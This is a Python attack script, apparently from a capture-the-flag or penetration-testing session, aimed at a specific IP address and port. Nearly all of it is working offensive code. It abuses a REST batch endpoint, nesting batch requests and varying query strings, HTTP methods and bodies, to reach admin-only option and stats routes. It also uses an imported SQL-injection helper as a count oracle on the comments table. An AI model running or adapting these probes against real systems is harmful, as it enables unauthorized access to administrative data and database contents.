# -*- coding: utf-8 -*-
"""Nested batch + subrequest query strings + comments-count oracle."""
import json, re, sys, time, requests, urllib3
sys.path.insert(0, ".")
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
PFX = "/lp-json/lp/v2"
ADM = PFX + "/admin/options"
STA = PFX + "/admin/stats"
P = PFX + "/ping"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}


def req(method, path, tries=3, **kw):
    last = None
    for i in range(tries):
        try:
            kw.setdefault("timeout", 25)
            h = dict(UA)
            h.update(kw.pop("headers", {}) or {})
            return requests.request(method, BASE + path, headers=h, **kw)
        except Exception as e:
            last = e
            time.sleep(0.8 * (i + 1))
    raise last


def batch(reqs, label):
    body = json.dumps({"requests": reqs})
    try:
        r = req("POST", "/lp-json/lp/v2/batch", data=body,
                headers={"Content-Type": "application/json"})
        print("%-40s %s" % (label, r.text[:700].replace("\n", " ")))
    except Exception as e:
        print("%-40s EXC %s" % (label, e))


print("=== comments count oracle (before)")
from sq import scalar
print("comments:", scalar("(select count(*) from comments)"))

print()
print("=== contact submit then recount")
req("POST", "/contact", data={"contact_name": "oracle1", "contact_msg": "count oracle probe"})
time.sleep(1)
print("comments:", scalar("(select count(*) from comments)"))

print()
print("=== nested batch carrying admin path")
batch([{"path": P}, {"path": PFX + "/batch", "method": "POST",
                     "body": {"requests": [{"path": ADM}]}}], "P, batch[ADM]")
batch([{"path": PFX + "/batch", "method": "POST",
        "body": {"requests": [{"path": ADM}]}}], "batch[ADM] top")
batch([{"path": PFX + "/batch", "method": "POST",
        "body": {"requests": [{"path": PFX + "/batch", "method": "POST",
                               "body": {"requests": [{"path": ADM}]}}]}}], "batch[batch[ADM]]")

print()
print("=== subrequest with query string on admin path")
batch([{"path": STA + "?secret=1"}], "STA?secret=1")
batch([{"path": ADM + "?x=1"}], "ADM?x=1")
batch([{"path": "bad"}, {"path": P}, {"path": STA + "?secret=1"}], "X,P,STA?secret=1")

print()
print("=== subrequest method variants on admin path")
for m in ["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD"]:
    batch([{"path": STA, "method": m}], "STA method=" + m)

print()
print("=== subrequest with body on admin path")
for body in [{"secret": 1}, {"secret": "1"}, {"user_login": "adm_7f59bf"},
             {"debug": 1}, {"internal": 1}]:
    batch([{"path": STA, "method": "POST", "body": body}], "STA POST body=" + json.dumps(body))
